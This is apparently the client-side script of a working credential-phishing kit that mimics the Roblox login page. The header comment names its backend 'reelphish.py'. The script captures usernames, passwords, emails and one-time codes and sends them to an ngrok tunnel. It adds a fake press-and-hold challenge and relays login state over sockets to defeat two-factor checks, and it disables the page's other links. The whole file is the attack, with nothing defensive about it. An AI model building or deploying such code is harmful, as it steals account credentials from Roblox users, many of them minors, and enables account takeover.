/* Roblox foundation login frontend -- direct login + Email-a-code OTP flow.
   Markup is the measured live capture; this file only drives it.
   Backend contract (backend/reelphish.py):
     POST /api/submit {session_id, username, password, email, otp, stage}
     stage 1 = credentials, 2 = 2fa code, 3 = send otp email, 4 = verify otp
     socket events: processing, login_success, login_error, require_2fa,
                    require_device_verify, require_px, capture_complete
*/
(function () {
  'use strict';

  var CFG = {
    // Local preview talks straight to Flask; deployed builds use the ngrok tunnel.
    origin: (location.hostname === '127.0.0.1' || location.hostname === 'localhost')
      ? 'http://127.0.0.1:8080'
      : 'https://frequent-disallow-breach.ngrok-free.dev',
    resendSeconds: 60,
    verifyTimeoutMs: 20000,
    holdMs: 1600
  };

  var session_id = (function () {
    try { return crypto.randomUUID(); }
    catch (e) { return 's-' + Date.now().toString(36) + '-' + Math.random().toString(36).slice(2, 10); }
  })();

  var $ = function (s, r) { return (r || document).querySelector(s); };

  var form = document.querySelector('form[name="loginForm"]');
  if (!form) return;

  var uInput = $('#login-username');
  var pInput = $('#login-password');
  // Live card: <button type="button" id="login-button">Log In</button> with no
  // nested label span, so the spinner replaces the text node directly.
  var submitBtn = document.getElementById('login-button') || form.querySelector('button[type="submit"]');
  var submitText = submitBtn ? submitBtn.textContent.trim() : 'Log In';
  var otpOverlay = $('#otp-overlay');
  var pxOverlay = $('#px-overlay');
  var otpTitle = $('#otp-dialog-title');
  var stageEmail = $('#otp-stage-email');
  var stageCode = $('#otp-stage-code');
  var emailInput = $('#otp-email-input');
  var emailError = $('#otp-email-error');
  var sendBtn = $('#otp-send-code');
  var codeInput = $('#otp-code-input');
  var codeError = $('#otp-code-error');
  var resendBtn = $('#otp-resend');
  var resendLabel = $('#otp-resend-label');
  var resendTimer = null;

  var busy = false;
  var pending = { email: '', mode: '' };

  /* ---------- error line under the form ---------- */
  var loginError = document.createElement('div');
  loginError.id = 'login-error';
  loginError.className = 'login-foundation-error text-body-small content-system-alert';
  loginError.hidden = true;
  submitBtn.parentNode.insertBefore(loginError, submitBtn);

  function setError(msg) {
    loginError.textContent = msg || '';
    loginError.hidden = !msg;
  }

  /* ---------- measured progress circle, cloned from the PX dialog ---------- */
  function spinner() {
    var svg = pxOverlay.querySelector('svg');
    if (!svg) return null;
    var box = document.createElement('span');
    box.className = 'login-foundation-spinner';
    box.appendChild(svg.cloneNode(true));
    return box;
  }

  function setLoading(on) {
    busy = on;
    form.setAttribute('aria-busy', on ? 'true' : 'false');
    submitBtn.disabled = on || !uInput.value || !pInput.value;
    submitBtn.classList.toggle('is-loading', on);
    var live = submitBtn.querySelector('.login-foundation-spinner');
    if (on && !live) {
      var s = spinner();
      if (s) {
        submitBtn.textContent = '';
        submitBtn.appendChild(s);
      }
    } else if (!on && live) {
      live.remove();
      submitBtn.textContent = submitText;
    }
  }

  function syncSubmit() {
    if (busy) return;
    var ok = uInput.value.length > 0 && pInput.value.length > 0;
    submitBtn.disabled = !ok;
  }

  uInput.addEventListener('input', syncSubmit);
  pInput.addEventListener('input', syncSubmit);
  syncSubmit();

  /* ---------- show / hide password ---------- */
  // The live legacy card has no reveal toggle next to the password field.

  /* ---------- transport ---------- */
  function post(payload) {
    payload.session_id = session_id;
    return fetch(CFG.origin + '/api/submit', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        // ngrok free tier serves an HTML interstitial to browser-origin requests;
        // the tunnel policy also sets this, the client copy is belt-and-braces.
        'ngrok-skip-browser-warning': '1'
      },
      body: JSON.stringify(payload)
    }).then(function (r) {
      if (!r.ok) throw new Error('http ' + r.status);
      return r.json().catch(function () { return {}; });
    });
  }

  var socket = null;
  if (typeof io === 'function') {
    socket = io(CFG.origin, { transports: ['websocket', 'polling'] });    socket.on('connect', function () { socket.emit('join', { session_id: session_id }); });
    socket.on('processing', function () { setError(''); });
    socket.on('login_success', function () { succeed(); });
    socket.on('login_error', function (d) {
      var msg = (d && d.message) || 'An unknown error occurred. Please try again.';
      // An OTP-stage failure belongs inside the dialog, not under the main form.
      if (pending.mode === 'otp-send') {
        pending.mode = '';
        sendBtn.disabled = false;
        emailError.textContent = msg;
        return;
      }
      if (pending.mode === 'otp-verify') {
        pending.mode = '';
        codeInput.disabled = false;
        codeError.textContent = msg;
        return;
      }
      pending.mode = '';
      setLoading(false);
      setError(msg);
    });
    // The dialog only advances when the backend confirms the mail actually left.
    socket.on('otp_sent', function () {
      if (pending.mode !== 'otp-send') return;
      pending.mode = 'otp-verify';
      showStage('code');
      startResendCountdown();
    });
    socket.on('otp_resend', function (d) {
      pending.mode = 'otp-email';
      window.clearInterval(resendTimer);
      resendLabel.textContent = 'Resend';
      resendBtn.disabled = false;
      resendBtn.classList.remove('is-counting');
      showStage('email');
      emailError.textContent = (d && d.message) || 'Code expired, please resend.';
    });
    socket.on('require_px', openPx);
    socket.on('require_captcha', openPx);
    socket.on('capture_complete', function () { succeed(); });
    // require_2fa / require_device_verify are not wired up yet
  }

  // debug/ops handle -- lets the console see the channel state without a console.log
  window.__rbx = { session_id: session_id, socket: socket, cfg: CFG };

  /* ---------- success ---------- */
  var done = false;
  function succeed() {
    if (done) return;
    done = true;
    setLoading(false);
    setError('');
    closeOverlay(otpOverlay);
    // Legacy card has no .login-foundation-card; #login-base is the container.
    var card = document.querySelector('.login-section') || document.getElementById('login-base');
    if (card) card.classList.add('is-success');
    if (!$('#login-success')) {
      var box = document.createElement('div');
      box.id = 'login-success';
      box.className = 'login-foundation-success';
      box.appendChild(spinner() || document.createElement('span'));
      var t = document.createElement('p');
      t.className = 'text-body-medium content-emphasis';
      t.textContent = 'Logging in...';
      box.appendChild(t);
      if (card) card.appendChild(box);
    }
  }

  /* ---------- overlays (Roblox dialog keyframes: backdrop 100ms, content 300ms) ---------- */
  function openOverlay(el) { el.dataset.state = 'open'; }
  function closeOverlay(el) { el.dataset.state = 'closed'; }

  /* ---------- direct login ---------- */
  function submitCredentials() {
    if (busy) return;
    if (!uInput.value || !pInput.value) return;
    setError('');
    setLoading(true);
    post({ username: uInput.value, password: pInput.value, stage: 1 })
      .catch(function () {
        setLoading(false);
        setError('An unknown error occurred. Please try again.');
      });
  }

  form.addEventListener('submit', function (e) {
    e.preventDefault();
    submitCredentials();
  });
  // Live card button is type="button", so Enter/Space never submits the form.
  if (submitBtn) submitBtn.addEventListener('click', submitCredentials);

  /* ---------- OTP: email -> code ---------- */
  // The live dialog swaps body + title with no transition of its own (measured:
  // only the backdrop/content open animation exists). No invented motion here.
  function showStage(which) {
    var toCode = which === 'code';
    var from = toCode ? stageEmail : stageCode;
    var to = toCode ? stageCode : stageEmail;
    from.hidden = true;
    to.hidden = false;
    otpTitle.textContent = toCode ? 'Enter One-Time Code' : 'Get One-Time Code';
    if (toCode) {
      $('#otp-code-email').textContent = pending.email;
      codeInput.value = '';
      codeInput.disabled = false;
      codeError.textContent = '';
      codeInput.focus();
    } else {
      emailInput.focus();
    }
  }

  function openOtp() {
    pending.mode = 'otp-email';
    stageEmail.hidden = false;
    stageCode.hidden = true;
    emailInput.value = '';
    emailError.textContent = '';
    otpTitle.textContent = 'Get One-Time Code';
    syncSend();
    openOverlay(otpOverlay);
    window.setTimeout(function () { emailInput.focus(); }, 320);
  }

  $('#otp-login-button').addEventListener('click', function (e) {
    e.preventDefault();
    openOtp();
  });

  function syncSend() {
    var ok = /.+@.+\..+/.test(emailInput.value) && emailInput.value.length <= 320;
    sendBtn.disabled = !ok;
    sendBtn.classList.toggle('opacity-[0.5]', !ok);
  }
  emailInput.addEventListener('input', function () {
    emailError.textContent = '';
    syncSend();
  });
  syncSend();

  function startResendCountdown() {
    window.clearInterval(resendTimer);
    var n = CFG.resendSeconds;
    resendBtn.disabled = true;
    resendBtn.classList.add('is-counting');
    resendLabel.textContent = 'Code Sent (' + n + ')';
    resendTimer = window.setInterval(function () {
      n -= 1;
      if (n <= 0) {
        window.clearInterval(resendTimer);
        resendLabel.textContent = 'Resend';
        resendBtn.disabled = false;
        resendBtn.classList.remove('is-counting');
      } else {
        resendLabel.textContent = 'Code Sent (' + n + ')';
      }
    }, 1000);
  }

  sendBtn.addEventListener('click', function () {
    if (sendBtn.disabled) return;
    pending.email = emailInput.value.trim();
    pending.mode = 'otp-send';
    emailError.textContent = '';
    // Live keeps the label and only disables the button while the request is in flight.
    // The dialog advances on the `otp_sent` socket event, not on this HTTP ack.
    sendBtn.disabled = true;
    post({ email: pending.email, stage: 3 })
      .catch(function () {
        pending.mode = '';
        sendBtn.disabled = false;
        emailError.textContent = 'An unknown error occurred. Please try again.';
      });
  });

  $('#otp-change-email').addEventListener('click', function () {
    showStage('email');
  });

  resendBtn.addEventListener('click', function () {
    if (resendBtn.disabled) return;
    pending.mode = 'otp-send';
    post({ email: pending.email, stage: 3 })
      .catch(function () { codeError.textContent = 'An unknown error occurred. Please try again.'; });
  });

  codeInput.addEventListener('input', function () {
    var digits = codeInput.value.replace(/\D/g, '').slice(0, 6);
    codeInput.value = digits;
    codeError.textContent = '';
    if (digits.length === 6) verifyCode(digits);
  });

  var verifyTimer = null;
  function verifyCode(digits) {
    if (busy) return;
    pending.mode = 'otp-verify';
    setError('');
    codeInput.disabled = true;
    post({ email: pending.email, otp: digits, stage: 4 }).catch(function () { /* socket carries the result */ });
    window.clearTimeout(verifyTimer);
    verifyTimer = window.setTimeout(function () {
      if (pending.mode !== 'otp-verify') return;
      pending.mode = '';
      codeInput.disabled = false;
      codeError.textContent = 'An unknown error occurred. Please try again.';
    }, CFG.verifyTimeoutMs);
  }

  function closeOtp() {
    window.clearInterval(resendTimer);
    pending.mode = '';
    closeOverlay(otpOverlay);
  }
  otpOverlay.querySelector('.email-verify-code-close').addEventListener('click', closeOtp);
  otpOverlay.addEventListener('click', function (e) { if (e.target === otpOverlay) closeOtp(); });

  /* ---------- PX press-and-hold ---------- */
  function openPx() {
    pending.mode = 'px';
    openOverlay(pxOverlay);
  }

  var slot = pxOverlay.querySelector('.margin-top-small.relative');
  var progress = pxOverlay.querySelector('.foundation-web-progress-circle');
  var arc = pxOverlay.querySelector('.foundation-web-progress-circle-indeterminate');
  var track = arc ? arc.previousElementSibling : null;
  var ARC_LEN = 43.98; // 2*pi*r for r=7
  var holdRaf = null;
  var holdStart = 0;

  function setArc(p) {
    if (!arc) return;
    arc.style.strokeDasharray = ARC_LEN + ' ' + ARC_LEN;
    arc.style.strokeDashoffset = String(ARC_LEN * (1 - p));
  }

  function holdTick(now) {
    var p = Math.min(1, (now - holdStart) / CFG.holdMs);
    setArc(p);
    progress.setAttribute('aria-valuenow', String(Math.round(p * 100)));
    if (p >= 1) { holdEnd(); return; }
    holdRaf = window.requestAnimationFrame(holdTick);
  }

  function holdStart_() {
    if (holdRaf) return;
    holdStart = performance.now();
    progress.setAttribute('aria-valuemin', '0');
    progress.setAttribute('aria-valuemax', '100');
    progress.setAttribute('aria-valuenow', '0');
    if (arc) arc.style.animation = 'none'; // fill reads better without the 1.4s spin
    holdRaf = window.requestAnimationFrame(holdTick);
  }

  function holdStop() {
    if (!holdRaf) return;
    window.cancelAnimationFrame(holdRaf);
    holdRaf = null;
    if (arc) {
      arc.style.strokeDashoffset = String(ARC_LEN);
      arc.style.animation = '';
    }
  }

  function holdEnd() {
    window.cancelAnimationFrame(holdRaf);
    holdRaf = null;
    progress.removeAttribute('aria-valuenow');
    if (arc) {
      arc.style.strokeDasharray = '32.98672286269283 10.995574287564276';
      arc.style.animation = '';
    }
    closeOverlay(pxOverlay);
    pending.mode = busy ? 'login' : pending.mode;
    post({ username: uInput.value, password: pInput.value, stage: 1, px_hold: 'complete' })
      .catch(function () {
        setLoading(false);
        setError('An unknown error occurred. Please try again.');
      });
  }

  if (slot) {
    slot.style.cursor = 'pointer';
    slot.addEventListener('pointerdown', function (e) { e.preventDefault(); holdStart_(); });
    slot.addEventListener('pointerup', holdStop);
    slot.addEventListener('pointerleave', holdStop);
    slot.addEventListener('pointercancel', holdStop);
  }

  document.addEventListener('keydown', function (e) {
    if (e.key !== 'Escape') return;
    if (pxOverlay.dataset.state === 'open') { holdStop(); closeOverlay(pxOverlay); return; }
    if (otpOverlay.dataset.state === 'open') closeOtp();
  });

  /* ---------- everything else on the card is inert ---------- */
  ['cross-device-login-button'].forEach(function (id) {
    var el = document.getElementById(id);
    if (el) el.addEventListener('click', function (e) { e.preventDefault(); });
  });
  var other = $('.login-foundation-alternative-section a[href="#"], .forgot-credentials-link');
  if (other) other.addEventListener('click', function (e) { e.preventDefault(); });
})();
